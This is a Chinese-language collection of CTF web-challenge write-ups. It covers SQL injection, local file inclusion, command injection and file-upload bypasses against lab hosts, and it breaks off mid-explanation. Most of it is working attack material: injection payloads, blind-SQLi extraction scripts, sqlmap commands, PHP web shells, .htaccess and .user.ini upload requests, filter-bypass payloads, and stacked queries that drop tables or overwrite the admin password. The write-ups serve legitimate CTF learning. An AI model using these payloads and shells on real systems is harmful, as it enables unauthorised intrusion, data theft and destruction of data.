---
title: "web题解"
tags:
  - ctf
  - 青岑CTF
  - web部分
---

# EZSQL

### >>EZSQL_7

这题将注释符(#和-- -)给禁用了，但我们有不用注释的方法

假设在源码中password的闭合方式是单引号，我们在最后注入payload，就会剩下一个单引号，这时候就可以使用`or '1'='1`来平衡掉单引号

这里我使用了`Yakit`来进行url编码（我觉得方便些），读者也可以探索burpsuit中编码工具的使用（我不会）

完整流程如下：

```sql
-1'union select 1,2,3,4 or '1'='1
```
=>编码后:
```url
-1%27union%20select%201%2C2%2C3%2C4%20or%20%271%27=%271
```

查表名:
```sql
-1'union select 1,group_concat(table_name),3,4 from information_schema.tables where table_schema=database() or '1'='2
```
=>编码后:
```url
-1%27union%20select%201%2Cgroup_concat%28table_name%29%2C3%2C4%20from%20information_schema.tables%20where%20table_schema=database%28%29%20or%20%271%27=%272
```
这里如果用`'1'='1`会回显一堆不知道啥玩意()
返回:flag

查列名:
```sql
-1'union select 1,group_concat(column_name),3,4 from information_schema.columns where table_name='flag' or '1'='2
```
=>编码后:
```url
-1%27union%20select%201%2Cgroup_concat%28column_name%29%2C3%2C4%20from%20information_schema.columns%20where%20table_name=%27flag%27%20or%20%271%27=%272
```
返回:id,name,passwd,secret

dump出来:
```sql
-1'union select 1,group_concat(secret),3,4 from flag where '1'='1
```
=>编码后:
```url
-1%27union%20select%201%2Cgroup_concat%28secret%29%2C3%2C4%20from%20flag%20where%20%271%27=%271
```
flag是出来了,但是这里很奇怪,前面用or都可以,但是这里只能用where

学无止境
### >>EZSQL_8

查找注入入口
```sql
admin'oorr/**/1=1#
```

查询列数
```sql
admin'oorrder/**/by/**/4#
```

查询回显位，在2处
```sql
-1'/**/uniunionon/**/selselectect/**/1,2,3,4#
```

查询表名
```sql
-1'/**/uniunionon/**/selselectect/**/1,group_concat(table_name),3,4/**/frfromom/**/infoorrmation_schema.tables/**/whewherere/**/table_schema=database()#
```

```text
=>flag
这里特别好玩，可以根据报错知道去除的是什么
```

查询列名
```sql
-1'/**/uniunionon/**/selselectect/**/1,group_concat(column_name),3,4/**/frfromom/**/infoorrmation_schema.columns/**/whewherere/**/table_name='flflagag'#
```

```sql
=>id,name,passwd,secret
```

查询secret
```sql
-1'/**/uniunionon/**/selselectect/**/1,secret,3,4/**/frfromom/**/flflagag# 
```

```text
=>flag{585ae802-f51d-4ff2-829b-925a0eb7ed73}
```

总结下来，本题主要是**重叠绕过**和**空格绕过**，空格可以用`/**/`代替，重叠绕过这里可以通过报错判断，比如过滤`or`后,输入的`order`就变成了`der`,于是用一个`or`分开两个字母,删除后就可以拼在一起了

这种直接给报错的题目,且做且珍惜()
### >>EZSQL_11

首先确认是**单引号闭合的数字型注入**

其次发现select被拦截了

查资料发现这是**堆叠注入**，使用分号执行多个语句。例如后台可能是这样：

```sql
SELECT * FROM products WHERE id = $id;
```

但是添加payload后:

```sql
SELECT * FROM products WHERE id = 1; DROP TABLE users; --
```

注入了一条drop语句.

然后是堆叠注入的**检测方法**:

手工通过以下语句（同时也是本题的方法）：

```sql
1'; SELECT SLEEP(5); --
```

或是：

```sql
1'; do sleep(5); --
```

列举表：

```sql
1'; show tables; --
```

然后就是`HANDLER`语句,在select被过滤的情况下,handler也可以查询:

```sql
1';handler flag open ; handler flag read first; --
```

得到flag

补充一个**修改**的语句
```sql
1; UPDATE users SET password='123456' WHERE username='admin';--
```

```sql
1; UPDATE users SET username=(SELECT flag FROM flag_table) WHERE id=1;--
```

**handler用法:**

打开表:

```sql
HANDLER 表名 OPEN;
```

读取表:

读取第一行:

```sql
HANDLER 表名 READ FIRST;
```

读取下一行:

```sql
HANDLER 表名 READ NEXT;
```

### >>EZSQL_12

来不及为堆叠注入哀悼了,接下来登场的是:

报错注入!

尝试万能密码:

```sql
1'or 1=1#
```

结果就提示我`Login successful.`

再次查询资料确定是**报错注入**

然后是检查有多少列:

```sql
admin'order by 3#
```
一直试到4报错,说明有3列

然后是通过报错信息来查找.

先看一下有关`updatexml()`,首先是基本用法:

`updatexml(xml_document, XPath_string, new_value)`

一般如下注入:

```sql
and updatexml(1, concat(0x7e, (查询语句), 0x7e), 1)--+
```

其中`0x7e`就是`~`,方便查看边界

**查询语句**用于盛放查看的数据.但要注意的是报错一次最多回显32个字符,所以需要使用`substr()`分段查看

```sql
and updatexml(1,concat(0x7e,(select group_concat(table_name) from information_schema.tables where table_schema=database()),0x7e),1) #
```


报错:`~flag,users~`

查看库名:

```sql
and updatexml(1,concat(0x7e,(select group_concat(schema_name) from information_schema.schemata),0x7e),1) #
```

报错:`~information_schema,user~`

查看列名:

```sql
and updatexml(1,concat(0x7e,(select group_concat(column_name) from information_schema.columns where table_name='flag'),0x7e),1) #
```

报错:`~id,flag~`

接下来就是分段查看flag:

```sql
and updatexml(1,concat(0x7e,(select substr(flag,1,30) from user.flag),0x7e),1) #
```

报错回显:`~flag{f53c2e4e-688f-4aac-80bb-b~`

第二段:

```sql
and updatexml(1,concat(0x7e,(select substr(flag,31,30) from user.flag),0x7e),1) #
```

报错回显:`~fa2af5e18b0}~`

拼在一块是:`flag{f53c2e4e-688f-4aac-80bb-bfa2af5e18b0}`

### >>EZSQL_13

布!尔!盲!注!

依旧人工猜表长:

```sql
1' and (select length(table_name) from information_schema.tables where table_schema=database() limit 0,1)=9#
```

从隔壁moe借一个脚本过来喵

```python
import requests  
from urllib.parse import quote  
  
url = "http://docker.qingcen.net:38913/?id="  
  
len_table_name = 9  
  
  
# 检payload是否通过  
def check(payload):  
    r = requests.get(f'{url}{quote(payload)}')  
    return "查询成功" in r.text  
  
  
# 二分查找  
def binary_research(payload):  
    lo, hi = 32, 127  
    while lo < hi:  
        mid = (lo + hi) // 2  
        if (check(f'{payload}{mid}#')):  
            lo = mid + 1  
        else:  
            hi = mid  
    return lo  
  
  
name = ""  
for i in range(1, len_table_name + 1):  
    payload1 = f"1' and (select ascii(substr(table_name,{i},1)) from information_schema.tables where table_schema=database() limit 0,1)>"  
    name += chr(binary_research(payload1))  
    print(f'we find {name}')  
  
print(name)
```

得到：employees、flag 

然后是爆破列名：

```sql
import requests  
from urllib.parse import quote  
  
url = "http://docker.qingcen.net:38913/?id="  
  
len_table_name = 10
  
  
# 检payload是否通过  
def check(payload):  
    r = requests.get(f'{url}{quote(payload)}')  
    return "查询成功" in r.text  
  
  
# 二分查找  
def binary_research(payload):  
    lo, hi = 32, 127  
    while lo < hi:  
        mid = (lo + hi) // 2  
        if (check(f'{payload}{mid}#')):  
            lo = mid + 1  
        else:  
            hi = mid  
    return lo  
  
  
name = ""  
for i in range(1, len_table_name + 1):  
    payload1 = f"1' and (select ascii(substr(column_name,{i},1)) from information_schema.columns where table_name='flag' limit 0,1)>"  
    name += chr(binary_research(payload1))  
    print(f'we find {name}')  
  
print(name)
```

找到：id、flag

最后是爆破flag

```sql
import requests  
from urllib.parse import quote  
  
url = "http://docker.qingcen.net:38913/?id="  
  
len_table_name = 10
  
  
# 检payload是否通过  
def check(payload):  
    r = requests.get(f'{url}{quote(payload)}')  
    return "查询成功" in r.text  
  
  
# 二分查找  
def binary_research(payload):  
    lo, hi = 32, 127  
    while lo < hi:  
        mid = (lo + hi) // 2  
        if (check(f'{payload}{mid}#')):  
            lo = mid + 1  
        else:  
            hi = mid  
    return lo  
  
  
name = ""  
for i in range(1, len_table_name + 1):  
    payload1 = f"1' and (select ascii(substr(flag,{i},1)) from flag limit 0,1)>"  
    name += chr(binary_research(payload1))  
    print(f'we find {name}')  
  
print(name)
```

得到flag


从学长那里学术剽窃一些过来：

| 类型       | bash                      |
| -------- | ------------------------- |
| 普通 ASCII | strings -a .DS_Store      |
| 扩展单字节字符  | strings -a -e S .DS_Store |
| UTF-16BE | strings -a -e b .DS_Store |
| UTF-16LE | strings -a -e l .DS_Store |
| UTF-32BE | strings -a -e B .DS_Store |
| UTF-32LE | strings -a -e L .DS_Store |
|          |                           |

其中utf-16be的长这样：
.archive
finder-cache-0
.sync_part_aa
finder-cache-1
.sync_part_ab
finder-cache-2
.sync_part_ac
finder-cache-3
.sync_part_ad
finder-cache-4
.sync_part_ae
finder-cache-5

依次访问文件夹，进行拼接得到：
H4sIAAAAAAAAA0vLSUyvTjVItExNtLTUNUg2TtU1MTEx1U1MtUzVTTMzTU5JS0yyNLc0rQUAaUZC9SoAAAA=

明显的开头特征说明是gzip编码，于是：
```python
import gzip  
import base64  
  
zip=b"H4sIAAAAAAAAA0vLSUyvTjVItExNtLTUNUg2TtU1MTEx1U1MtUzVTTMzTU5JS0yyNLc0rQUAaUZC9SoAAAA="  
  
zip=base64.b64decode(zip)  
text=gzip.decompress(zip).decode("utf-8")  
print(text)
```

### >>EZSQL_14

来不及为布尔盲注哀悼了，接下来登场的是————时间盲注！

使用sqlmap进行自动注入

首先直接爆破表名：

```bash
py sqlmap.py -u "http://docker.qingcen.net:38207/?id=1" --technique=T --sql-query="select group_concat(table_name) from information_schema.tables where table_schema=database()" --batch
```

得到表名flag，接着爆破列名：

```bash
py sqlmap.py -u "http://docker.qingcen.net:38207/?id=1" --technique=T --sql-query="select group_concat(column_name) from information_schema.columns where table_name='flag'" --batch
```

得到列名flag，接下来爆破flag列：

```bash
py sqlmap.py -u "http://docker.qingcen.net:38207/?id=1" --technique=T --sql-query="select group_concat(flag) from flag" --batch
```

人类首次迎来大自动时代

### >>EZSQL_15

宽字节注入，原理较为简单，利用了GBK编码的原理,只需要将平常的`‘`更改为`%df%27`即可,抓包以及编码在Yakit中进行,其余同普通的联合注入操作即可.
### >>EZSQL_16

sqlite类型的注入，有一点点不一样，比如注释只能用`--`

查询表名：

```sql
admin'union select 1,group_concat(name),3,4 from sqlite_master where type='table' limlit 1,2--
```

返回admin,flag

```sql
admin'union select 1,sql,3,4 from sqlite_master where type='table' and name='flag' limit 0,1--
```

返回 CREATE TABLE flag (id INTEGER, name TEXT, passwd TEXT, secret TEXT)

查看数据：

```sql
admin'union select 1,secret,3,4 from flag limit 1,2--
```

藏在了第二行，有点阴险

flag得手
### >>EZSQL_17

sqlite版本的布尔盲注，依旧老代码

```python
import requests  
from urllib.parse import quote  
  
url = "http://docker.qingcen.net:45030/?id="  
  
len_table_name = 10
  
  
# 检payload是否通过  
def check(payload):  
    r = requests.get(f'{url}{quote(payload)}')  
    return "查询成功" in r.text  
  
  
# 二分查找  
def binary_research(payload):  
    lo, hi = 32, 127  
    while lo < hi:  
        mid = (lo + hi) // 2  
        if (check(f'{payload}{mid} -- ')):  
            lo = mid + 1  
        else:  
            hi = mid  
    return lo  
  
  
name = ""  
for i in range(1, len_table_name + 1):  
    payload1 = f"1' and (select unicode(substr(name,{i},1)) from sqlite_master where type='table' limit 1 offset 0)>"  
    name += chr(binary_research(payload1))  
    print(f'we find {name}')  
  
print(name)
```

表名：employees 以及flag 

然后是爆破列名

```python
import requests  
from urllib.parse import quote  
  
url = "http://docker.qingcen.net:45030/?id="  
  
len_table_name = 50  
  
  
# 检payload是否通过  
def check(payload):  
    r = requests.get(f'{url}{quote(payload)}')  
    return "查询成功" in r.text  
  
  
# 二分查找  
def binary_research(payload):  
    lo, hi = 32, 127  
    while lo < hi:  
        mid = (lo + hi) // 2  
        if (check(f'{payload}{mid} -- ')):  
            lo = mid + 1  
        else:  
            hi = mid  
    return lo  
  
  
name = ""  
for i in range(1, len_table_name + 1):  
    payload1 = f"1' and (select unicode(substr(sql,{i},1)) from sqlite_master where type='table' and name='flag' limit 0,1)>"  
    name += chr(binary_research(payload1))  
    print(f'we find {name}')  
  
print(name)
```

得到：`we find CREATE TABLE flag (id INTEGER, flag TEXT)`

最后的最后——

```python
import requests  
from urllib.parse import quote  
  
url = "http://docker.qingcen.net:45030/?id="  
  
len_table_name = 50  
  
  
# 检payload是否通过  
def check(payload):  
    r = requests.get(f'{url}{quote(payload)}')  
    return "查询成功" in r.text  
  
  
# 二分查找  
def binary_research(payload):  
    lo, hi = 32, 127  
    while lo < hi:  
        mid = (lo + hi) // 2  
        if (check(f'{payload}{mid} -- ')):  
            lo = mid + 1  
        else:  
            hi = mid  
    return lo  
  
  
name = ""  
for i in range(1, len_table_name + 1):  
    payload1 = f"1' and (select unicode(substr(flag,{i},1)) from flag limit 0,1)>"  
    name += chr(binary_research(payload1))  
    print(f'we find {name}')  
  
print(name)
```

得到flag

### >>EZSQL_18

提供了注册的窗口，属于是二次注入

内部结构可能如下：

```sql
SELECT * FROM users WHERE username='$username' AND password='$password'
```

分别检测username对应数据库中已保存的某个用户，检测password是否正确

注册时输入：`admin'or '1'='1`，相当于：

```sql
SELECT * FROM users WHERE username='admin'or '1'='1' AND password='$password'
```

username检测为真，即username=1，进入了admin用户中

打开笔记即可得到flag
### >>EZSQL_19

相较于上一题的二次注入，同时又加上了**联合注入**

payloads：

```sql
-1'union select 1,2#
```

```sql
-1'union select 1,group_concat(table_name) from information_schema.tables where table_schema=database()#
```

返回：user_notes,users,flags

```sql
-1'union select 1,group_concat(column_name) from information_schema.columns where table_name='flags'#
```

返回：flag

查询flag ：

```sql
-1'union select 1,group_concat(flag) from flags#
```

### >>EZSQL_20

布尔盲注

`未找到对应公告。`=>false


首先是原始一点的方法

注意：一些常见关键字被认为是**非法**的，题解给出了其他方法：

```sql
and hex((select database())) like '65%'
and hex((select database())) like '657A%'
and hex((select database())) like '657A73%'
```

如上使用like作为前缀比较
## EZFI
### EZFL_1

目录穿越，得到目标文件是`flag.php`,但不能查看源码，只能查看执行后的结果

于是使用`php://filter`过滤,编码方式为`convert.base64-encode`,源文件`resource=../../flag.php`

得到base64编码的flag

### EZFL_3

首先确定是**lfe**（本地文件包含）

```url
?file=php://filter/convert.base64-encode/resource=../../../etc/passwd
```

查询成功

提示后台是`<!-- include($file); -->`

尝试`data`伪协议,如下:

```url
?file=data://text/plain,<?php system('id'); ?>
```

成功返回

于是尝试抓取名字中含flag1的文件:

```url
?file=data://text/plain,<?php system('find / -name *flag* 2>/dev/null'); ?>
```

解析:`find /`:从根目录开始查找

`-name *flag*`:匹配文件名含flag的文件

`2>/dev/null`:将错误信息全部丢掉

最后找到一坨:`/flag-dqSTKBkzzCcplh9nvubR3bYXKxQ4VD.txt`就是flag的所在地

### EZFL_4

本题限制了php带url中的输入，但是没有限制大小写

```url
?file=data://text/plain,<?Php system('find / -name *flag* 2>/dev/null'); ?>
```

返回：/var/www/html/flag.php

由于限制了php，可以使用base64编码绕过

`/?file=data://text/plain;base64,PD9waHAgc3lzdGVtKCJjYXQgZmxhZy5waHAiKTsgPz4=`

文件属于php文件，以后要记得：php文件不会显示在屏幕上，要抓包或者打开f12查看

### EZFL_5

本题通过input完成，通过构造post方法得到flag

payload
```url
fetch("/?file=Php://input", {
    method: "POST",
    body: "<?php system('cat flag.php');?>"
})
.then(r => r.text())
.then(data => console.log(data));

```

## 注意！text要加（）

## EZCMD

### EZCMD_4

可以看到他禁止了大多数的Linux命令的函数，但是我们可以使用shell去运行一个外部命令：

```text
cmd=php -r require(pack(c5,47,102,108,97,103));
```

- 于是可以让 `php -r` 再执行一段 PHP 代码
- `pack(c5,47,102,108,97,103)` 会拼出字符串 `/flag`
- `require(...)` 会把 `/flag` 当 PHP 文件载入；flag 文件内容本身会直接输出出来

这段话的原理是

- `php`
  调用 PHP 命令行解释器
- `-r`
  表示“直接执行后面这段 PHP 代码”，不需要写 `<?php ?>`
- `require(...)`
  把某个文件包含进来并执行/输出
- `pack(c5,47,102,108,97,103)`
  这部分是在动态拼字符串

`pack(...)` 这一段的作用是把数字转成字符：

- `47` -> `/`
- `102` -> `f`
- `108` -> `l`
- `97` -> `a`
- `103` -> `g`

### EZCMD_5


先学习一下有关linux的知识：

根目录下的**bin**文件夹，全称为**binaries（二进制文件）**，存放了系统中用到的基本的可执行命令，包括cat,base64.ls等等

举个例子，本题想要让我们读取`/flag.txt`文件，就可以这么写：

```cmd
/bin/cat /flag.txt
```

但是这里禁用了所有字母，那么就可以使用通配符`?`来匹配，就像这样：

```cmd
/???/????64 /????.???
```

好了喵

### EZCMD_6

换成了`eval()`,可以执行php指令.附上payload:

```php
qc=system('cat /flag');
```

### EZCMD_7

怎么又是正则表达式?我忍你很久了!!!

这题比较简单,只需要绕过即可

```get
?qc=system('cat /fl'.'ag');
```

### EZCMD_8

system被禁止，使用`readfile()`查看flag

```php
?qc=readfile('/fl'.'ag');
```

### EZCMD_9

分号被禁，但php语法中除了分号还有`?>`也可以当作是结束标签

payload:

```php
?qc=system('cat ../../../flag.txt')?>
```

### EZCMD_10

linux基础

`|`管道符代表前一个指令的输出作为后一个指令的输入

`find` 会扫描目录所有文件的文件名

`xargs`  切分后当作参数递给后面的指令

\`\` 反引号可以当指令执行,等价于`shell_exec()`

本题payload: 
```text
?qc=echo `find | xargs cat`;
```

### EZCMD_11

```php
preg_replace($pattern, $replacement, $subject)
//            正则模式    替换成什么    在哪个字符串里替换
```

附上题目源码：

```php
<?php  
$re = isset($_GET['re']) ? $_GET['re'] : '';  
$str = isset($_GET['str']) ? $_GET['str'] : '';  
  
if ($re === '' || $str === '') {    
	highlight_file(__FILE__);  
    exit;  
}  
  
echo preg_replace(    
	'/(' . $re . ')/ei',
    'strtolower("\\1")',
        $str  
);
```

只看主体`preg_replease()`部分，最重要的就是**\e修饰符**,在正则部分拼接了一个组`($re)`,称为第一个组.分组规则如下:

**分组编号规则：按左括号出现的顺序，从 1 开始。**

在替换部分是一个函数`strtolower()`包裹了`\\1`,代表组1匹配到的内容.

要注意,`+`会被解析为空格,所以要替换为`%2B`

所以payload如下:

```php
?re=\S%2B&str=${system(cat.chr(32).chr(47).flag)}
```

或者将`\S%2B`换成`\.%2B`也是可以的

### EZCMD_12

?qc=(~"%8C%86%8C%8B%9A%92")(~"%9C%9E%8B%DF%D0%99%93%9E%98");

由于全是高位字节,能够绕过preg

`~`将""内容全部取反,也就是`255-i`,得到:

`("system")("cat /flag")`

转换算法：

```python
string = b"cat /flag"  
list_str = []  
for i in string:  
    list_str.append("%%%02X" % (255 - i))   # 十六进制，大写  
print("".join(list_str))
```

### EZCMD_13

`exec()` 默认**不会把命令输出直接打印到网页上**。它只是执行命令，返回最后一行结果；源码里没有 `echo exec(...)`，也没有用数组接收输出，所以页面上看不到结果。

`exec()` 这个函数本身的作用是：**让服务器执行一条系统命令**。  
它的“副作用”不是指 `exec()` 自己偷偷做了什么，而是指：**命令虽然没有回显到网页，但命令执行后可以改变服务器状态**。

攻击思路：我们用 `>` 把命令结果写成网页文件，再访问文件拿 flag。

payload:`http://docker.qingcen.net:48544/?qc=cat%20/flag%20%3E%20flag_out.txt`

url解码后 `cat /flag > flag_out.txt`

### EZCMD_14

?qc=1;}system("cat%20/flag");/*

这题的核心是 **`create_function()` 代码拼接注入**。  
`create_function($args, $code)` 会动态创建一个匿名函数，本质上会把第二个参数当作 PHP 代码处理。

这没问题，只是创建了一个函数，而且源码没有调用它，所以页面没什么额外输出。  
漏洞在于 `qc` 没有任何过滤，直接拼进了函数体。我们传：`1;}system('cat /flag');//`

拼接后变成：`return 1;}system('cat /flag');//;`

拆开看：return 1; 先正常结束 `return` 语句。

}: 提前闭合 `create_function` 生成的匿名函数体。

`system('cat /flag');`  
逃到函数体外，执行系统命令读取 `/flag`。

payload:  
`?qc=1;}system('cat /flag');//`

## EZFL

### EZFL_2

尝试base64编码，返回no way

于是换个转换方式：

convert.iconv.utf-8.utf-16

就是将utf-8转换为utf-16，如果返回乱码也可以用py转换为utf-8

运气比较好，直接返回了flag

完整payload

```url
file=php://filter/convert.iconv.utf-8.utf-16/resource=flag.php
```

iconv ==> **international conversion**国际化转换


## EZFU

额外：

文件后缀+`. .`可以实现空白检测绕过
大写绕过
空格绕过
	在文件后缀加空格即可（要抓包）
	条件是目标系统是win
后缀加点绕过
`%00`截断：
	上传一个jpg木马文件，在路径中改为`/upload/evil.php%00`,实际上得到的是`/upload/evil.php%00/21312465785723.jpg`,也就是说后面的内容被**截断**了，只剩下了`evil.php`，访问时也时访问`evil.php`
`::$DATA`绕过
	如下：
		![Pasted image 20261018114929.png](../../../Pasted%20image%2020261018114929)
	将此处的filename后面加上`::$DATA`，系统会自动删除
	访问时要注意访问php文件
双写后缀绕过
	 pphphp
	
### EZFU

上传一个php文件，然后在页面中打开

思路是在env中找到flag，即`env | grep -i flag`

上传一个文件(.php)

```php
<?php
if(isset($_GET['cmd'])){
    system($_GET['cmd']);
}
else{
    echo "OK!!!!";
}
?>
```


上传至服务器，进入相应地址，使用get发送：

`?cmd=env | grep -i flag`

得到flag

### EZFU_1

只允许上传图片文件，直接关闭javascript即可

`ctrl+shift+p`，禁用javascript，按照EZFU操作即可

### EZFU_2

将文件后缀改为`.phtml`即可。

官方wp
它本质上和 `.php` 很像，都是给 PHP 解析器处理的文件。很多 Apache + PHP 环境里，下面这些后缀都可能被当成 PHP 执行：

`.php .phtml .php3 .php4 .php5 .phar`

### EZFU_3
检查文件头，就将文件头改为gif的：`GIF89a`

上传一个图片，抓包将内容改为php木马， 同时修改后缀位`.phtml`

这里检测的原理是文件头是否为php，同时检测文件头是否满足要求

### EZFU_4&5

发现\<?php ?>标签被识别了，于是换用\<?= =>来执行木马

如下:

```php
<?= isset($_GET['cmd'])?system($_GET['cmd']):"OK" ?>
```

不要忘了加上`.phtml`和文件头`GIF89a`

### EZFU_6

system被过滤了，于是尝试使用变量拼接来执行危险代码

```php
GIF89a
<?= isset($_GET['cmd'])?($_GET['a'])($_GET['cmd']):"OK" ?>
```

a=system&b=env即可

### EZFU_7

**文件上传不上去？将content-type改为image/gif**
```text
Content-Type: image/gif
```

这题相比上一题又加了一层：`.phtml`、`.php`、`.php5`  
原理：`.htaccess` 是 Apache 的目录级配置文件。它放在 `/uploads/` 目录下后，会影响这个目录里的文件解析规则。

你上传的 `.htaccess` 内容如果是：`AddType application/x-httpd-php .jpg`  
意思是：在当前目录下，把 .jpg 文件也交给 PHP 解释器执行

首先先上传.htaccess文件

```text
POST / HTTP/1.1
Host: docker.qingcen.net:37919
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryAHjJ6GBfitlqSViA
Accept: */*
Origin: http://docker.qingcen.net:37919
Referer: http://docker.qingcen.net:37919/
Connection: keep-alive

------WebKitFormBoundaryAHjJ6GBfitlqSViA
Content-Disposition: form-data; name="image"; filename=".htaccess"
Content-Type: image/gif

AddType application/x-httpd-php .jpg
------WebKitFormBoundaryAHjJ6GBfitlqSViA--
```

看到如下就是返回成功：

```text
File uploaded successfully

[uploads/.htaccess](http://docker.qingcen.net:37919/uploads/.htaccess)
```

再上传 `shell.jpg`：`GIF89a<?=($_GET[0])($_GET[1])?>`  
所以我们先上传正常的图片，然后抓包

```text
POST / HTTP/1.1
Host: docker.qingcen.net:37919
Content-Length: 818
Accept-Language: zh-CN,zh;q=0.9
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/141.0.0.0 Safari/537.36
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryKkUL8aDH5OE79yvE
Accept: */*
Origin: http://docker.qingcen.net:37919
Referer: http://docker.qingcen.net:37919/
Accept-Encoding: gzip, deflate, br
Connection: keep-alive

------WebKitFormBoundaryKkUL8aDH5OE79yvE
Content-Disposition: form-data; name="image"; filename="1.jpg"
Content-Type: image/jpeg

GIF89a<?=($_GET[0])($_GET[1])?>
------WebKitFormBoundaryKkUL8aDH5OE79yvE--
```

然后上传成功：

```text
File uploaded successfully

[uploads/1.jpg](http://docker.qingcen.net:37919/uploads/1.jpg)
```

我们测试一下是否上传成功：`http://docker.qingcen.net:37919/uploads/1.jpg?0=system&1=id`

返回：`GIF89auid=33(www-data) gid=33(www-data) groups=33(www-data) uid=33(www-data) gid=33(www-data) groups=33(www-data)`  
执行成功，最后我们执行payload:

`view-source:http://docker.qingcen.net:37919/uploads/1.jpg?0=system&1=env%20%7C%20grep%20-i%20flag`

### EZFU_8

考点是：`.user.ini` 是 PHP-CGI/FPM 的目录级配置文件，`auto_prepend_file=shell.jpg` 会让同目录下的 PHP 文件执行前，先包含并执行 `shell.jpg`。所以 `shell.jpg` 本身不需要被 Apache 当 PHP 解析，只要访问 `/uploads/index.php`，PHP 就会自动把它 prepend 进去执行。

先正常上传一张图片，然后 Burp 抓包，把文件名和内容改成这样：

```text
Content-Disposition: form-data; name="image"; filename=".user.ini"
Content-Type: image/jpeg

auto_prepend_file=shell.jpg
```

```text
POST / HTTP/1.1
Host: docker.qingcen.net:47851
Content-Length: 818
Accept-Language: zh-CN,zh;q=0.9
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/141.0.0.0 Safari/537.36
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryMTY0jszsn53EyeBS
Accept: */*
Origin: http://docker.qingcen.net:47851
Referer: http://docker.qingcen.net:47851/
Accept-Encoding: gzip, deflate, br
Connection: keep-alive

------WebKitFormBoundaryMTY0jszsn53EyeBS
Content-Disposition: form-data; name="image"; filename=".user.ini"
Content-Type: image/jpeg

auto_prepend_file=shell.jpg

------WebKitFormBoundaryMTY0jszsn53EyeBS--
```

这一步的作用是告诉 PHP：以后执行当前目录下的 PHP 文件前，先自动包含 shell.jpg

看到这个就是上传成功

```text
File uploaded successfully

[uploads/.user.ini](http://docker.qingcen.net:47851/uploads/.user.ini)
```

再上传一张图片，Burp 抓包改成：

```text
POST / HTTP/1.1
Host: docker.qingcen.net:47851
Content-Length: 818
Accept-Language: zh-CN,zh;q=0.9
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/141.0.0.0 Safari/537.36
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryRRivB6vYAkfs4zAB
Accept: */*
Origin: http://docker.qingcen.net:47851
Referer: http://docker.qingcen.net:47851/
Accept-Encoding: gzip, deflate, br
Connection: keep-alive

------WebKitFormBoundaryRRivB6vYAkfs4zAB
Content-Disposition: form-data; name="image"; filename="shell.jpg"
Content-Type: image/jpeg

GIF89a
<?=($_GET[0])($_GET[1])?>
------WebKitFormBoundaryRRivB6vYAkfs4zAB--
```

看到这个就是成功了

```text
File uploaded successfully

[uploads/shell.jpg](http://docker.qingcen.net:47851/uploads/shell.jpg)
```

注意：这关不要直接访问 `shell.jpg`，因为它不会被 Apache 当 PHP 解析，我们需要访问index.php来自动执行shell.jpg里的内容

最后的payload读取flag  
`http://docker.qingcen.net:47851/uploads/index.php?0=system&1=env%20%7C%20grep%20-i%20flag`

### EZFU_9

这题需要先找到密码，通过路径穿越得到password（大概是`?doc=../../../../etc/passwd`下面）

登录后提示上传`.bz2`文件，在linux中使用`bzip2`指令加密`.phtml`木马文件，上传访问即可。

完整流程如下：

进入登录入口，路径穿越得到密码(6UmQQktls5qS)

发现上传入口，将注入指令的phtml文件转换为bz2格式

```php
<?php
    if(isset($_GET['cmd']))
        {
            system($_GET['cmd']);
        }
    else
        {
            echo "you did it";
        }
?>
```

使用linux系统压缩，如下：

```bash
$ bzip2 ez.php
```

或者使用压缩软件，读者自行尝试

上传访问显示`you did it`，上传成功

提示：本次的flag在根目录下，完整的流程应该是先`ls -la /`查找flag，然后直接`cat /flag`即可
### EZFU_11

这题属于**文件竞争**

上传php文件后发现访问404，说明文件可能被**删除**了

尝试不断发送php文件，使用bp完成**连续请求**

payload模式设置为null，将次数设置大一点

在攻击的过程中访问文件，注入指令即可

### EZFU_12

这题我真绷不住了，只要手速快就可以读取到flag
（就在根目录）

### EZFU_13

什么康神出的题（！）

利用到了有关zip文件的**符号链接（软链接）特性**，也叫做**symlink**

在注释中找到`<!-- flag in /C000000quer.txt -->`,

符号链接是什么？是一种特殊的数据，本身不存放数据，可以存放一个**路径字符串**，指向一个文件或是目录，类似于一种**快捷方式**

linux系统在读取`link.txt`时，会自动跟随到目标，打印目标的内容。通过这种方法绕过漏洞

以下是构建evil恶意压缩包：

```bash
ln -s /C000000quer.txt link.txt
#ln link,创建链接的指令
#-s symbolic,创建符号链接,不加-s就是硬链接
zip -y evil.zip link.txt
#-y 表示不跟随链接,直接将link.txt的内容当成普通1数据放到压缩包里面
```

上传,下载,得到flag

### EZFU_14

<临时！！！>

首先使用dirsearch扫描网站

```text
[10:55:47] 403 -  286B  - /.htpasswds
[10:55:47] 403 -  286B  - /.httr-oauth
[10:56:13] 200 -    1KB - /index.php.bak
```

发现index.php有备份文件，下载下来查看

```php
<?php
error_reporting(0);

$message = '';
$details = [];
$uploadedName = '';

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    if (!isset($_FILES['photo']) || $_FILES['photo']['error'] !== UPLOAD_ERR_OK) {
        $message = 'Upload failed. Please choose another photo.';
    } else {
        $uploadedName = $_FILES['photo']['name'];
        $extension = strtolower(pathinfo($uploadedName, PATHINFO_EXTENSION));

        if ($extension !== 'jpg') {
            $message = 'Only .jpg photos can enter the archive.';
        } else {
            $target = __DIR__ . '/uploads/' . $uploadedName;

            if (!move_uploaded_file($_FILES['photo']['tmp_name'], $target)) {
                $message = 'The archive could not store this photo.';
            } else {
                chdir(__DIR__);
                $command = 'file uploads/' . $uploadedName . ' 2>&1';
                exec($command, $details, $status);
                $message = $status === 0
                    ? 'Photo archived. The darkroom report is ready.'
                    : 'Photo archived, but the darkroom report looks unusual.';
            }
        }
    }
}
?>

```

我们审计代码后发现关键代码

```bash
$command = 'file uploads/' . $uploadedName . ' 2>&1';
                exec($command, $details, $status);
```

这段代码的意思是：**把上传后的文件路径拼成一条系统命令，然后在服务器上执行**。

逐行看：  
`$command = 'file uploads/' . $uploadedName . ' 2>&1';`

这行是在拼字符串。假设你上传的文件名是：a.jpg,那么 $command 最后会变成：  
`file uploads/a.jpg 2>&1`

```text

这里各部分含义是：

